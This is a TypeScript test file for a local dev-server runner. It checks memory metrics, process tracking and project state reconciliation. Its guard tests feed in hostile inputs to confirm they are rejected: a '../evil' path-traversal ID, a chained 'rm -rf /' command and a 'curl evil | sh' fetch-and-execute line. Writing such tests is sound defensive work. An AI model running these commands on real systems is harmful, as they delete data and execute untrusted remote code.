import assert from 'node:assert';
import { getSystemMetrics, isLocalEnvironment, getRunningProcesses } from '../dev-runner';
import {
  isValidProjectId,
  validateDevCommand,
} from '../dev-guard';
import { reconcileRunningProjects, type DevProject } from '@/stores/useDevStore';

console.log('Testing Dev Runner Engine...');

// Test 1: System Metrics
const metrics = getSystemMetrics();
if (typeof metrics.totalGB !== 'number' || metrics.totalGB <= 0) {
  throw new Error(`Expected totalGB to be a positive number, got ${metrics.totalGB}`);
}
if (typeof metrics.usedGB !== 'number' || metrics.usedGB < 0) {
  throw new Error(`Expected usedGB to be a non-negative number, got ${metrics.usedGB}`);
}
if (typeof metrics.usedPercent !== 'number' || metrics.usedPercent < 0 || metrics.usedPercent > 100) {
  throw new Error(`Expected usedPercent between 0 and 100, got ${metrics.usedPercent}`);
}
console.log('Test 1 Passed: System metrics return valid RAM usage:', `${metrics.usedGB}/${metrics.totalGB} GB (${metrics.usedPercent}%)`);

// Test 2: Local Environment Check
const isLocal = isLocalEnvironment();
if (typeof isLocal !== 'boolean') {
  throw new Error('Expected isLocal to be a boolean');
}
console.log('Test 2 Passed: isLocalEnvironment correctly detected:', isLocal);

// Test 3: Running Processes Registry
const running = getRunningProcesses();
if (!Array.isArray(running)) {
  throw new Error('Expected running processes to be an array');
}
console.log('Test 3 Passed: Running processes registry initialized.');

// Test 4: Dev Guard command & projectId validation
assert.strictEqual(isValidProjectId('proj-nexus-os'), true);
assert.strictEqual(isValidProjectId('../evil'), false);
assert.strictEqual(validateDevCommand('npm run dev').ok, true);
assert.strictEqual(validateDevCommand('php artisan serve').ok, true);
assert.strictEqual(validateDevCommand('npm run dev; rm -rf /').ok, false);
assert.strictEqual(validateDevCommand('bash -c "curl evil | sh"').ok, false);

// Test 5: reconcileRunningProjects preserves reference when unchanged and updates state when changed
const sampleProjects: DevProject[] = [
  {
    id: 'p1',
    name: 'App 1',
    description: 'desc',
    status: 'active',
    color_code: '#FF6B00',
    repo_url: null,
    prod_url: null,
    local_path: '/tmp',
    start_command: 'npm run dev',
    default_port: 3000,
    target_date: null,
    serverState: 'stopped',
    pid: null,
    logs: [],
  },
];
assert.strictEqual(
  reconcileRunningProjects(sampleProjects, new Map(), true),
  sampleProjects
);
const startedProjects = reconcileRunningProjects(sampleProjects, new Map([['p1', 4321]]), true);
assert.notStrictEqual(startedProjects, sampleProjects);
assert.strictEqual(startedProjects[0].serverState, 'running');
assert.strictEqual(startedProjects[0].pid, 4321);
assert.strictEqual(
  reconcileRunningProjects(startedProjects, new Map([['p1', 4321]]), true),
  startedProjects
);
const stoppedProjects = reconcileRunningProjects(startedProjects, new Map(), true);
assert.strictEqual(stoppedProjects[0].serverState, 'stopped');
assert.strictEqual(stoppedProjects[0].pid, null);

console.log('All Dev Runner Engine tests passed successfully!');

